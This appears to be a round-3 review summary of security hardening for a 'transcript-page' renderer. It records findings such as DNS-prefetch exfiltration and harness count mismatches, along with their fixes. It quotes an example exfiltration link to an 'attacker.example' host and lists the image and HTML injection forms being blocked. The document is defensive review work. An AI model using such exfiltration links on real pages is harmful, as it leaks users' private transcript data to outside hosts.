# Round 3 — `transcript-page` — coordinator

```yaml
round: 3
fixes_nontrivial: true
subject: transcript-page
halves:
  claude: ran
  codex: gap
findings:
  - {id: R3-CL-H1, severity: High, aim: deliverable, fix_induced: false, component: page-render, disposition: fixed}
  - {id: R3-CI-M1, severity: Medium, aim: harness, fix_induced: false, component: harness-registration, disposition: fixed}
  - {id: R3-CL-M2, severity: Medium, aim: harness, fix_induced: false, component: explainer-serve, disposition: fixed}
  - {id: R3-CL-I1, severity: Info, aim: deliverable, fix_induced: false, component: page-render, disposition: noted}
  - {id: R3-CL-I2, severity: Info, aim: deliverable, fix_induced: false, component: explainer-serve, disposition: noted}
```

**Subject:** the round-2 fold `79eea91b..5a6af993` and the master merge `e18b9a6f` (PR #698 in). Claude reviewed
`e18b9a6f`: no BLOCKER measured, NOT CONVERGED. The round-2 fold held: no image form reached another host
(reference-style, image-in-link, entity-encoded, `//`/backslash, credentials-in-URL), no raw HTML (`<style>`,
`<base>`, meta refresh, prefetch link, form) survived, no hostile input ran script, the nonce is fresh per
response, `default-src 'none'` is set. The merge re-derives: master 384 / 704a0a3097ad615a, HEAD 387 /
8255b64aba2347ff, the difference exactly transcript-page's 3 edges; `expected_count` 114 is honest.

**R3-CL-H1 (not fix-induced):** on an `http:` page a browser may resolve a link's host in DNS before any click
(DNS prefetch), so `[x](https://<text>.attacker.example/)` could carry transcript text off the machine as a lookup,
and the CSP does not govern DNS. Measured: the remote anchors render and the response has no
`X-DNS-Prefetch-Control`. NOT measured: the lookup itself (no real browser). Fix, decided: `<meta
http-equiv="x-dns-prefetch-control" content="off">` first in `<head>`, the same header from the page response;
a case and a mutation for each.

**R3-CI-M1 (from the round-1 fold, found by PR #699's CI, not by the reviewer):** HARNESS_TREE gained jsdom's
38-package closure, but `check-canonical-source.py`'s STAGEABLE_PREFIXES did not, so its self-test is red
(`verify`) and mutation shard 2's control run is CANNOT RUN. Fix: add the same closure there, from the one
source rather than a second hand-typed list if the code allows it.

**R3-CL-M2 (from the round-1 fold):** `explainer-serve.py:69` says 444 cases, the suite runs 448;
`check-selftest-counts` is rc 1 on it. Fix: the count.

**Info, no action:** I1 — `selfImg`'s `catch` returning the raw URL stays green (an unparseable URL is one a
browser will not load either). I2 — a same-origin image can GET the server's own routes (e.g. `/latest`); no
transcript text leaves the machine that way.

REVIEW GAP: codex — alternation
